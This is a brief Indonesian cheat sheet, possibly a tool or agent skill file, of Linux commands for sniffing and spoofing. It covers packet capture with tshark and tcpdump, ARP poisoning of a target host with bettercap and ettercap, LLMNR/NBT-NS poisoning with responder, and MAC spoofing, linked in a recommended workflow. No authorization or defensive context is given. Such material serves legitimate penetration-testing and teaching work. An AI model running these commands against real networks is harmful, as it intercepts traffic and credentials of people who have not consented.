# 🕵️ Sniffing & Spoofing

Capture traffic, MITM, ARP/DNS spoof, manipulasi MAC. Umumnya butuh **root**.

## Tools Utama & Contoh Penggunaan

### 1. Wireshark / tshark — packet analyzer
```bash
wireshark
tshark -i eth0 -f "tcp port 80" -w capture.pcap
```

### 2. tcpdump — CLI capture
```bash
tcpdump -i eth0 -w traffic.pcap
tcpdump -i eth0 -A 'port 80'
```

### 3. bettercap — modern MITM framework
```bash
bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.1.10; arp.spoof on; net.sniff on"
```

### 4. ettercap — ARP poisoning klasik
```bash
ettercap -T -i eth0 -M arp /192.168.1.10// /192.168.1.1//
```

### 5. responder — LLMNR/NBT-NS poisoning
```bash
responder -I eth0 -wrf
```

### 6. macchanger — spoof MAC
```bash
macchanger -r eth0
macchanger -m 00:11:22:33:44:55 eth0
```

## Workflow Rekomendasi
```
macchanger → bettercap/ettercap (ARP spoof) → tcpdump/wireshark (capture) → analisa
```


##lakukan skill ini di ubuntu debian dan perangkat linux lainnnya 
